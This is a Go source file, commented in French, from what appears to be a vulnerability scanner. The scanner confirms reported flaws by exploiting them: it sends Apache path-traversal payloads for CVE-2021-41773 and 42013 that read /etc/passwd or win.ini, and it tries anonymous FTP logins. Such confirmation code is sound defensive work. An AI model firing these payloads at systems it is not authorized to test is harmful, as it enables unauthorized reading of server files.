package agent

import (
	"context"
	"crypto/tls"
	"fmt"
	"net"
	"net/http"
	"strconv"
	"strings"
	"time"
)

// Preuve active, mais NON destructive. « Pour défendre il faut savoir attaquer » : au lieu de
// seulement reconnaître une faille d'après la version, VsOllama la confirme en la touchant pour
// de vrai — sans rien casser, sans charge destructrice, sans déni de service, et seulement sur une
// adresse déclarée (vérifié en amont par planScan). La preuve s'arrête à la confirmation : on lit
// de quoi prouver, puis on s'arrête. Rien n'est modifié, effacé ni rendu indisponible.

const proveMark = "✅ CONFIRMÉ (preuve non destructive)"

// confirmVulns touche le service pour confirmer les failles reconnues par la version, quand une
// preuve sûre existe. Appelée pendant quoi=failles, avec le contexte et l'hôte.
func confirmVulns(ctx context.Context, host string, s *svc) {
	// Traversée de chemin Apache (CVE-2021-41773 / 42013) : prouvée en lisant un fichier système.
	for i, v := range s.vulns {
		if strings.Contains(v, "41773") || strings.Contains(v, "42013") {
			if proveApacheTraversal(ctx, host, s.port) {
				s.vulns[i] = v + "  → " + proveMark + " : traversée de chemin exploitable (un fichier système a pu être lu, contenu non affiché)"
			}
		}
	}
	// FTP anonyme : faiblesse de configuration, indépendante de la version. Prouvée par une connexion.
	if s.port == 21 || s.name == "ftp" {
		if ok, _ := tryFTP(ctx, host, "anonymous", "anonymous@vsollama"); ok {
			s.vulns = append(s.vulns, "Accès FTP anonyme autorisé — risque moyen — "+proveMark+" ; correction : désactiver l'accès anonyme")
		}
	}
}

// proveApacheTraversal envoie les charges connues de traversée de chemin et regarde si un fichier
// système ressort. Lecture seule : rien n'est écrit ni supprimé sur la cible.
func proveApacheTraversal(ctx context.Context, host string, port int) bool {
	scheme := "http"
	addr := net.JoinHostPort(host, strconv.Itoa(port))
	if isTLSPort(ctx, addr) {
		scheme = "https"
	}
	cl := &http.Client{
		Timeout:       6 * time.Second,
		Transport:     &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}},
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}
	base := fmt.Sprintf("%s://%s:%d", scheme, host, port)
	// Variantes classiques (41773 simple encodage, 42013 double encodage), sur des préfixes usuels.
	payloads := []string{
		"/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
		"/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
		"/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd",
		"/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/windows/win.ini",
	}
	for _, p := range payloads {
		if ctx.Err() != nil {
			return false
		}
		res, body := webGet(ctx, cl, base+p)
		if res == nil || res.StatusCode != 200 {
			continue
		}
		// Signatures d'un vrai fichier système, Linux ou Windows.
		if strings.Contains(body, "root:") || strings.Contains(body, "daemon:") || strings.Contains(strings.ToLower(body), "[extensions]") || strings.Contains(strings.ToLower(body), "for 16-bit app support") {
			return true
		}
	}
	return false
}
